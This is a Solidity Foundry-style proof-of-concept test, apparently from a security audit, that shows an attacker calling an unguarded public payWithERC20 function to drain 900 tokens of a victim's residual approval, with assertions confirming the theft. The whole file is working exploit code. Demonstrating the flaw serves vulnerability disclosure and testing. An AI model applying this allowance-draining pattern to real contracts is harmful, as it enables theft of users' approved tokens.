// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_9104_L05_r1 is ExhibitHarness {
    address constant VICTIM = address(0xBEEF);
    address constant ATTACKER = address(0xCAFE);

    function exploit() internal override {
        _impact("token_decimals", 18);
        _victim(VICTIM);
        _attacker(ATTACKER);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));

        // Admin configures payment token and update cost (normal setup)
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setUpdateCreateAgentTokenCost(address(mockToken), 100e18);

        // Victim (worker) funds and approves protocol for normal update-cost payment
        mockToken.mint(VICTIM, 1000e18);
        vm.prank(VICTIM);
        mockToken.approve(address(blueprint), 1000e18);

        uint256 victimBefore = mockToken.balanceOf(VICTIM);

        // Attacker exploits unguarded public payWithERC20 to drain residual allowance
        vm.prank(ATTACKER);
        blueprint.payWithERC20(address(mockToken), 900e18, VICTIM, ATTACKER);

        assertEq(mockToken.balanceOf(ATTACKER), 900e18, "attacker did not drain allowance");
        assertLt(mockToken.balanceOf(VICTIM), victimBefore, "victim not drained");
    }
}
